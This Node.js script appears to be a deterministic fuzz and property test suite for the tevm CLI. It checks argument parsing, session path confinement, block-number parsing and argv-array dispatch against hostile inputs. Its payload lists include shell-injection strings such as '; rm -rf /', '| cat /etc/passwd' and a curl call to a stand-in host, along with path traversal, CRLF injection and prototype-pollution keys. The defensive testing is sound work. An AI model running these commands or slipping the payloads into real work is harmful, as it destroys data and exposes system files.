#!/usr/bin/env node
/**
 * Deterministic adversarial fuzz & property suite for evmts/tevm-cli.
 *
 * Exercises 750+ randomized CLI argument vectors, flags, ports, RPC URLs,
 * session names, JSON envelopes, and shell command-injection / path-traversal
 * payloads against @tevm/cli and tevm-run, verifying zero unhandled crashes,
 * strict session path confinement, and pure argv-array dispatch.
 *
 * Usage:
 *   node scripts/fuzz.mjs [--trials <n>] [--seed <u32>] [--help]
 */
import { existsSync } from 'node:fs'
import path, { dirname, resolve } from 'node:path'
import { performance } from 'node:perf_hooks'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { createSeededRng, readIntFlag } from './fuzz-options.mjs'

if (process.argv.includes('--help') || process.argv.includes('-h')) {
	console.log(`fuzz — Adversarial CLI args, flags, ports, RPC URLs & injection fuzzer

Usage:
  node scripts/fuzz.mjs [options]

Options:
  --trials <n>   Number of randomized fuzz trials (default: 750)
  --seed <u32>   Deterministic PRNG seed (default: 0x7e7c1101)
  -h, --help     Show this help message`)
	process.exit(0)
}

// The shared readIntFlag accepts positive counts. Seeds also allow zero and must fit a u32.
function readSeed(fallback) {
	const idx = process.argv.indexOf('--seed')
	if (idx === -1) return fallback
	const value = process.argv[idx + 1]
	const seed = Number(value)
	if (!value?.trim() || !Number.isInteger(seed) || seed < 0 || seed > 0xffffffff) {
		throw new Error(`Invalid --seed value: ${String(value)}`)
	}
	return seed
}

const TRIALS = readIntFlag('--trials', 750)
const SEED = readSeed(0x7e7c1101)

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..')
const distGlobalOpts = resolve(ROOT, 'packages/tevm-cli/dist/utils/global-options.js')
if (!existsSync(distGlobalOpts)) {
	console.error('Missing built @tevm/cli artifacts. Run `pnpm build` first.')
	process.exit(1)
}

const { formatGlobalOptionsError, normalizeGlobalOptions } = await import(pathToFileURL(distGlobalOpts).href)
const { getSessionPath, normalizeSessionState, parseSessionBlockNumber } = await import(
	pathToFileURL(resolve(ROOT, 'packages/tevm-cli/dist/utils/session.js')).href
)
const { formatJsonFailure, formatJsonSuccess } = await import(
	pathToFileURL(resolve(ROOT, 'packages/tevm-cli/dist/utils/output.js')).href
)
const { options: serveOptions } = await import(
	pathToFileURL(resolve(ROOT, 'packages/tevm-cli/dist/commands/serve.js')).href
)
const { parseArgs } = await import(pathToFileURL(resolve(ROOT, 'packages/tevm-run/src/parseArgs.js')).href)
const { runArgs } = await import(pathToFileURL(resolve(ROOT, 'packages/tevm-run/src/runArgs.js')).href)

function assert(cond, msg) {
	if (!cond) throw new Error(`FUZZ INVARIANT VIOLATION: ${msg}`)
	assertions++
}

const INJECTION_PAYLOADS = [
	'; rm -rf /',
	'$(whoami)',
	'`id`',
	'| cat /etc/passwd',
	'&& echo pwned',
	'../../../etc/passwd',
	'..\\..\\windows\\system32',
	'session\0evil',
	'session\ninjected',
	'session\r\nHeader: bad',
	'" OR 1=1 --',
	'$(curl http://evil.invalid)',
	'--eval=process.exit(1)',
	'__proto__',
	'constructor',
	'prototype',
]

const RPC_URLS = [
	'http://localhost:8545',
	'http://127.0.0.1:8545',
	'https://mainnet.optimism.io',
	'ws://localhost:8546',
	'wss://eth.example.invalid/ws',
	'http://[::1]:8545',
	'javascript:alert(1)',
	'file:///etc/passwd',
	'http://127.0.0.1:8545; id',
	'not-a-url',
	'',
	'http://user:pass@localhost:99999/path?a=1&b=$(id)',
]

const COMMANDS = ['call', 'deploy', 'serve', 'mine', 'get-block-number', 'get-account', 'session', 'compile', 'unknown']
const PORTS = [-1, 0, 1, 80, 8545, 65535, 65536, 999999, Number.NaN, Number.POSITIVE_INFINITY, '8545', '8545; id', null]
const VALID_SESSION_CHARS = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789._-'

function pick(rng, arr) {
	return arr[Math.floor(rng() * arr.length)]
}

function randomString(rng, maxLen) {
	const len = Math.floor(rng() * (maxLen + 1))
	let out = ''
	for (let i = 0; i < len; i++) {
		out += String.fromCharCode(32 + Math.floor(rng() * 95))
	}
	return out
}

function randomValidSession(rng) {
	const len = 1 + Math.floor(rng() * 18)
	let out = ''
	for (let i = 0; i < len; i++) {
		out += VALID_SESSION_CHARS[Math.floor(rng() * VALID_SESSION_CHARS.length)]
	}
	return out
}

const rng = createSeededRng(SEED)
const started = performance.now()
const savedJson = process.env['TEVM_JSON']
const savedSession = process.env['TEVM_SESSION']
const origConsoleError = console.error
console.error = () => {}

let assertions = 0

try {
	for (let t = 0; t < TRIALS; t++) {
		delete process.env['TEVM_JSON']
		delete process.env['TEVM_SESSION']

		// 1. Randomized CLI argument vectors, flags, RPC URLs, ports, and injection strings
		const cmd = pick(rng, COMMANDS)
		const rpc = pick(rng, RPC_URLS)
		const payload = pick(rng, INJECTION_PAYLOADS)
		const port = pick(rng, PORTS)
		const useJson = rng() < 0.5
		const inlineSession = rng() < 0.5
		const sessionVal = rng() < 0.5 ? randomValidSession(rng) : payload

		const baseArgs = [cmd, '--rpc', rpc, '--port', String(port), '--data', payload]
		const argv = ['node', 'tevm', ...baseArgs]
		if (useJson) argv.push(rng() < 0.5 ? '--json' : '--json=true')
		else if (rng() < 0.3) argv.push('--no-json')

		const omitSessionValue = rng() < 0.15
		if (omitSessionValue) {
			argv.push('--session')
		} else if (inlineSession) {
			argv.push(`--session=${sessionVal}`)
		} else {
			argv.push('--session', sessionVal)
		}

		if (omitSessionValue || (!inlineSession && sessionVal.startsWith('-'))) {
			let err
			try {
				normalizeGlobalOptions(argv)
			} catch (error) {
				err = error
			}
			assert(err instanceof Error && err.message === '--session requires a name', `trial ${t}: expected session error`)
			const rendered = formatGlobalOptionsError(argv, err)
			if (useJson) {
				const parsed = JSON.parse(rendered.text)
				assert(
					rendered.stream === 'stdout' &&
						parsed.ok === false &&
						parsed.command === cmd &&
						parsed.error?.message === err.message,
					`trial ${t}: invalid JSON error envelope`,
				)
			} else {
				assert(rendered.stream === 'stderr' && rendered.text.startsWith('error: '), `trial ${t}: invalid stderr format`)
			}
		} else {
			const res = normalizeGlobalOptions(argv)
			assert(res.json === useJson, `trial ${t}: unexpected JSON mode`)
			assert(res.session === sessionVal, `trial ${t}: session value changed`)
			const expected = ['node', 'tevm', ...baseArgs]
			assert(
				Array.isArray(res.argv) &&
					res.argv.length === expected.length &&
					expected.every((arg, i) => res.argv[i] === arg),
				`trial ${t}: normalized arguments changed`,
			)
		}

		// 2. Session path confinement against path traversal & command-injection payloads
		const candidateSession = t % 3 === 0 ? payload : t % 3 === 1 ? randomValidSession(rng) : randomString(rng, 24)
		const sessionDir = '/tmp/tevm-fuzz-sessions'
		try {
			const resolved = getSessionPath(candidateSession, sessionDir)
			assert(/^[a-zA-Z0-9._-]+$/.test(candidateSession), `trial ${t}: invalid session accepted: ${candidateSession}`)
			assert(!candidateSession.includes('..') || path.dirname(resolved) === sessionDir, `trial ${t}: path escaped dir`)
			assert(path.dirname(resolved) === sessionDir, `trial ${t}: session path escaped ${sessionDir}: ${resolved}`)
		} catch (err) {
			assert(err instanceof Error, `trial ${t}: getSessionPath threw non-Error`)
			assert(
				err.message.includes('Session names may contain only'),
				`trial ${t}: unexpected session error: ${err.message}`,
			)
		}

		// 3. Session block number strict canonical decimal parser
		const blockCand =
			t % 4 === 0
				? String(Math.floor(rng() * 100_000_000))
				: t % 4 === 1
					? `-${Math.floor(rng() * 1000)}`
					: t % 4 === 2
						? payload
						: `0x${Math.floor(rng() * 1e6).toString(16)}`
		const isCanonical = /^(0|[1-9][0-9]*)$/.test(blockCand)
		if (isCanonical) {
			assert(parseSessionBlockNumber(blockCand, 'blockNumber') === BigInt(blockCand), `trial ${t}: valid block failed`)
		} else {
			let threw = false
			try {
				parseSessionBlockNumber(blockCand, 'blockNumber')
			} catch (err) {
				assert(err instanceof Error && err.message.includes('Invalid blockNumber'), `trial ${t}: bad block error`)
				threw = true
			}
			assert(threw, `trial ${t}: non-canonical block accepted: ${blockCand}`)
		}

		// 4. Serve options Zod schema validation across randomized ports & fork RPC URLs
		const serveParse = serveOptions.safeParse({
			port,
			host: rng() < 0.5 ? '127.0.0.1' : payload,
			fork: rpc,
			chainId: rng() < 0.5 ? '900' : payload,
			forkBlockNumber: blockCand,
			loggingLevel: 'info',
			verbose: rng() < 0.5,
		})
		if (typeof port === 'number' && Number.isFinite(port)) {
			assert(serveParse.success === true, `trial ${t}: finite numeric port should satisfy Zod number schema`)
		} else {
			assert(serveParse.success === false, `trial ${t}: non-finite/string port must fail Zod number schema`)
		}

		// 5. tevm-run parseArgs & runArgs dispatch safety (pure argv array, zero shell concatenation)
		const scriptCandidate = rng() < 0.5 ? `./scripts/job-${t}.ts` : rng() < 0.5 ? `${payload}.ts` : `--unknown-${t}`
		const forwarded = [rpc, payload, '--port', String(port)]
		const rawRunArgv = ['bun', '/usr/local/bin/tevm-run', scriptCandidate, ...forwarded]
		if (scriptCandidate.startsWith('-')) {
			let rejection
			try {
				parseArgs(rawRunArgv)
			} catch (err) {
				rejection = err
			}
			assert(
				rejection instanceof TypeError && rejection.code === 'ERR_PARSE_ARGS_UNKNOWN_OPTION',
				`trial ${t}: expected unknown option rejection for ${scriptCandidate}`,
			)
		} else {
			const parsed = parseArgs(rawRunArgv)
			assert(parsed.positionals[0] === scriptCandidate, `trial ${t}: scriptPath mismatch`)
			assert(parsed.positionals.length === 1 + forwarded.length, `trial ${t}: forwarded count mismatch`)
			const bunArgs = runArgs(parsed.positionals[0], parsed.positionals.slice(1))
			assert(Array.isArray(bunArgs) && bunArgs[0] === 'run', `trial ${t}: runArgs must start with 'run'`)
			assert(bunArgs[3] === scriptCandidate, `trial ${t}: script passed as isolated argv element`)
			// Forwarded payloads stay strictly isolated in individual argv slots
			for (let k = 0; k < forwarded.length; k++) {
				assert(bunArgs[4 + k] === forwarded[k], `trial ${t}: forwarded arg ${k} mutated`)
			}
			assert(bunArgs.length === 4 + forwarded.length, `trial ${t}: unexpected extra arguments in dispatch`)
		}

		// 6. JSON envelope serialization resilience with BigInt, injection strings, and storage normalization
		const okJson = formatJsonSuccess(cmd, { port: String(port), rpc, payload, gas: BigInt(t) * 21000n })
		const okParsed = JSON.parse(okJson)
		assert(okParsed.ok === true && okParsed.command === cmd, `trial ${t}: formatJsonSuccess envelope invalid`)

		const failJson = formatJsonFailure(cmd, new Error(payload))
		const failParsed = JSON.parse(failJson)
		assert(failParsed.ok === false && failParsed.error.message === payload, `trial ${t}: formatJsonFailure invalid`)

		if (t % 10 === 0) {
			const norm = normalizeSessionState({
				state: { '0x01': { storage: { '0x00': `0x${(t + 1).toString(16)}` } } },
			})
			const slotVal = norm.state['0x01'].storage['0x00']
			assert(/^0x[0-9a-fA-F]{64}$/.test(slotVal), `trial ${t}: normalized storage word not 32 bytes: ${slotVal}`)
			assert(BigInt(slotVal) === BigInt(t + 1), `trial ${t}: storage value changed during normalization`)
		}
	}
} finally {
	console.error = origConsoleError
	if (savedJson === undefined) delete process.env['TEVM_JSON']
	else process.env['TEVM_JSON'] = savedJson
	if (savedSession === undefined) delete process.env['TEVM_SESSION']
	else process.env['TEVM_SESSION'] = savedSession
}

const elapsedMs = (performance.now() - started).toFixed(1)
console.log(
	`fuzz OK: ${TRIALS} adversarial CLI/flag/port/RPC-URL/injection trials (${assertions} assertions) passed in ${elapsedMs}ms [seed=0x${SEED.toString(16)}]`,
)
